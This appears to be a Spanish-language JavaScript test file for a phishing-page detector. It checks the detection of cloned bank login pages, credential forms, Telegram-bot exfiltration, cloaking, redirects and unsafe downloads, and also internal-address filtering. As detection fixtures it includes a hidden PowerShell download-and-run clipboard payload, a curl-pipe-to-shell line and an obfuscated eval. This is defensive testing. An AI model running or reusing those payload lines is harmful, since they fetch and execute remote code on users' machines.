import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { describe, test } from 'node:test'
import { esArchivoPeligroso, leerPagina, sinEntidades } from '../../../supabase/functions/safelink-enriquecer/pagina.js'
import { esIpv4, ipInterna, nombreInterno, sinCorchetes } from '../../../supabase/functions/safelink-enriquecer/red.js'

const URL_FALSA = 'https://robo.example.net/ingreso'
const leer = (html, url = URL_FALSA) => leerPagina(html, url)

describe('leerPagina', () => {
  test('una página que copia a un banco', () => {
    const pagina = leer(`<html><head><title>Banco Galicia &#8211; Online Banking</title><link rel="icon" href="https://www.galicia.ar/favicon.ico"></head>
      <body><!-- saved from url=(0022)https://www.galicia.ar/ --><img class="logo" alt="Banco Galicia" src="https://www.galicia.ar/logo.png"><h1>Ingres&aacute;</h1>
      <form action="https://otro.example.org/recibir.php"><input name="dni"><input type='password' name='x'></form></body></html>`)
    assert.equal(pagina.titulo, 'Banco Galicia – Online Banking')
    assert.equal(pagina.encabezado, 'Ingresá')
    assert.equal(pagina.logo, 'Banco Galicia')
    assert.equal(pagina.formulario_clave, true)
    assert.equal(pagina.formulario_otro, 'otro.example.org')
    assert.equal(pagina.copiada_de, 'www.galicia.ar')
    assert.deepEqual(pagina.recursos_de, ['www.galicia.ar'])
  })

  test('los campos de una tarjeta', () => {
    assert.equal(leer('<input autocomplete="cc-number">').formulario_tarjeta, true)
    assert.equal(leer('<input name="cvv">').formulario_tarjeta, true)
    assert.equal(leer('<input placeholder="Número de tarjeta">').formulario_tarjeta, true)
    assert.equal(leer('<input name="email"><p>Aceptamos tarjetas</p>').formulario_tarjeta, false)
  })

  test('lo que se escribe se va a un chat de Telegram', () => {
    assert.equal(leer('<script>fetch("https://api.telegram.org/bot123:ABC/sendMessage?chat_id=1")</script>').manda_a_bot, true)
    assert.equal(leer('<a href="https://t.me/canal">Telegram</a>').manda_a_bot, false)
  })

  test('un control que tapa la página', () => {
    assert.equal(leer('<title>Verificación</title><p>Un segundo</p><script src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script>').control, true)
    assert.equal(leer('<p>Confirmá</p><script src="https://www.google.com/recaptcha/api.js?onload=ya&render=explicit"></script>').control, true)
    assert.equal(leer('<p>Hola</p><script src="https://www.google.com/recaptcha/api.js?render=6LcAbCdEf"></script>').control, false)
    assert.equal(leer('<input type="password"><script src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script>').control, false)
    assert.equal(leer(`<p>${'Turnos y consultas. '.repeat(20)}</p><script src="https://js.hcaptcha.com/1/api.js"></script>`).control, false)
  })

  test('te hace pegar una orden en la computadora', () => {
    const trampa = leer('<h1>Verificá que no sos un robot</h1><p>Apretá Windows + R, después Ctrl + V y Enter</p><script>navigator.clipboard.writeText("powershell -w hidden iwr https://x.example.net")</script>')
    assert.equal(trampa.pega_orden, true)
    const guia = leer('<h1>Instalar</h1><pre>curl -fsSL https://ejemplo.example.net | sh</pre><p>Copiá y pegá el comando en la terminal.</p>')
    assert.equal(guia.pega_orden, false)
  })

  test('sigue los saltos que se hacen con código solo en páginas casi vacías', () => {
    assert.equal(leer('<p>Redirigiendo…</p><script>window.location.href = "https://final.example.org/a"</script>').meta_destino, 'https://final.example.org/a')
    assert.equal(leer('<script>location.replace("https://final.example.org/b")</script>').meta_destino, 'https://final.example.org/b')
    const larga = `<p>${'Texto de una nota común. '.repeat(20)}</p><script>function ir() { location.href = "https://otro.example.org" }</script>`
    assert.equal(leer(larga).meta_destino, null)
  })

  test('el refresco automático a otro sitio, en cualquier orden', () => {
    assert.equal(leer('<meta http-equiv="refresh" content="0; url=https://final.example.org/x">').meta_destino, 'https://final.example.org/x')
    assert.equal(leer('<meta content="0;URL=\'https://final.example.org/y\'" http-equiv="Refresh">').meta_destino, 'https://final.example.org/y')
    assert.equal(leer('<meta http-equiv="refresh" content="300">').meta_destino, null)
    assert.equal(leer('<meta http-equiv="refresh" content="0; url=/otra">').meta_destino, null)
  })

  test('un marco que ocupa toda la página', () => {
    const pagina = leer('<iframe src="https://otro.example.org" style="width:100%;height:100vh"></iframe>')
    assert.equal(pagina.iframe_otro, 'otro.example.org')
    assert.equal(pagina.iframe_entero, true)
    assert.equal(leer(`<p>${'nota '.repeat(80)}</p><iframe width="100%" src="https://otro.example.org"></iframe>`).iframe_entero, false)
  })

  test('el contenido escondido', () => {
    assert.equal(leer('<script>document.write(unescape("%3Ch1%3E"))</script>').escondida, true)
    assert.equal(leer(`<p>${'nota '.repeat(80)}</p><script>eval(atob("eA=="))</script>`).escondida, false)
  })

  test('suscribirse a un boletín no es mandar tus datos a otro sitio', () => {
    assert.equal(leer('<form action="https://tienda.us1.list-manage.com/subscribe"><input name="email"></form>').formulario_otro, null)
    assert.equal(leer('<form action="/buscar"></form><form action="https://otro.example.org/x"><input type="password"></form>').formulario_otro, 'otro.example.org')
  })

  test('una página común no levanta nada', () => {
    const pagina = leer('<title>Panadería La Espiga</title><h1>Pan casero</h1><p>Abrimos de 8 a 20.</p><form action="/buscar"><input name="q"></form>')
    assert.deepEqual(
      Object.entries(pagina).filter(([clave, valor]) => !['titulo', 'encabezado', 'logo'].includes(clave) && valor && valor.length !== 0),
      [],
    )
  })

  test('no se deja engañar por un HTML armado a propósito', () => {
    assert.equal(leer('<div "><input type=password name=x><p title="">').formulario_clave, true)
    assert.equal(leer('<!--><input type=password>-->').formulario_clave, true)
    assert.equal(leer('<input data-x=">" type=password>').formulario_clave, true)
    assert.equal(leer('<base href="https://otro.example.org/"><form action="recibir.php"><input type=password></form>').formulario_otro, 'otro.example.org')
    assert.equal(leer('<form action="/ok"><input type=password><button formaction="https://otro.example.org/x">Entrar</button></form>').formulario_otro, 'otro.example.org')
    assert.equal(leer('<meta http-equiv=refresh content="0;https://final.example.org/z">').meta_destino, 'https://final.example.org/z')
    assert.equal(leer('<!-- <input type=password> --><p>Hola</p>').formulario_clave, false)
    assert.equal(leer('<textarea><input type=password></textarea>').formulario_clave, false)
    assert.equal(leer('<p>Escribí tu contra<b>seña</b></p>').pide_datos, true)
  })

  test('una página enorme o rota se lee rápido', () => {
    const N = 60_000
    const roturas = [
      '<'.repeat(N * 4),
      `<form ${'a="b" '.repeat(N)}`,
      `<br${' '.repeat(N * 4)}`,
      `<script>${'location = '.repeat(N / 2)}`,
      '%20'.repeat(N),
      ...['<form ', '<form>', '<script>', '<title>', '<h1>', '<!--', '<!', '<?', '<meta ', '<img ', '<iframe ', '<a b="', "<a b='", '</script', '&#', 'saved from url = ', 'mirrored from a.'].map((trozo) => trozo.repeat(Math.ceil((N * 4) / trozo.length))),
    ]
    for (const rotura of roturas) {
      const inicio = performance.now()
      leer(rotura)
      assert.ok(performance.now() - inicio < 1500, rotura.slice(0, 20))
    }
    assert.equal(leer('').titulo, null)
    assert.equal(leer(null).pide_datos, false)
  })
})

test('sinEntidades', () => {
  assert.equal(sinEntidades('A&ntilde;o &#38; &#x41; &nada;'), 'Año & A &nada;')
  assert.equal(sinEntidades(null), '')
})

describe('esArchivoPeligroso', () => {
  test('por el nombre, por la dirección o por el tipo', () => {
    assert.equal(esArchivoPeligroso('application/octet-stream', 'attachment; filename="banco.apk"', URL_FALSA), true)
    assert.equal(esArchivoPeligroso('application/octet-stream', '', 'https://x.example.net/instalar.msi'), true)
    assert.equal(esArchivoPeligroso('application/vnd.android.package-archive', '', URL_FALSA), true)
    assert.equal(esArchivoPeligroso('application/x-apple-aspen-config', '', URL_FALSA), true)
  })

  test('un documento o un guion de la página no son una descarga peligrosa', () => {
    assert.equal(esArchivoPeligroso('application/pdf', 'inline; filename="factura.pdf"', 'https://x.example.net/factura.pdf'), false)
    assert.equal(esArchivoPeligroso('text/javascript', '', 'https://x.example.net/app.js'), false)
    assert.equal(esArchivoPeligroso('text/html', '', 'https://x.example.net/como-abrir-un.apk'), false)
  })
})

describe('direcciones internas', () => {
  test('las redes privadas y locales', () => {
    for (const ip of ['127.0.0.1', '10.1.2.3', '192.168.0.1', '172.20.1.1', '169.254.169.254', '100.64.0.1', '0.0.0.0', '224.0.0.1', '::1', '::', 'fe80::1', 'fc00::1', 'fec0::1', '::ffff:127.0.0.1', '64:ff9b::7f00:1', '2002:7f00:1::', '::7f00:1', 'basura::x::y']) {
      assert.equal(ipInterna(ip), true, ip)
    }
    for (const ip of ['8.8.8.8', '200.45.1.1', '172.32.0.1', '100.128.0.1', '2606:4700::1111', '::ffff:8.8.8.8']) {
      assert.equal(ipInterna(ip), false, ip)
    }
  })

  test('los nombres de adentro', () => {
    for (const host of ['localhost', 'router', 'nas.local', 'x.internal', 'metadata.google.internal', '1.0.0.127.in-addr.arpa']) assert.equal(nombreInterno(host), true, host)
    assert.equal(nombreInterno('galicia.ar'), false)
    assert.equal(sinCorchetes('[::1]'), '::1')
    assert.equal(esIpv4('1.2.3.4'), true)
  })

  test('la función de la foto usa las mismas reglas', () => {
    const una = readFileSync(new URL('../../../supabase/functions/safelink-enriquecer/red.js', import.meta.url), 'utf8')
    const otra = readFileSync(new URL('../../../api/_lib/red.js', import.meta.url), 'utf8')
    assert.equal(una, otra)
  })
})
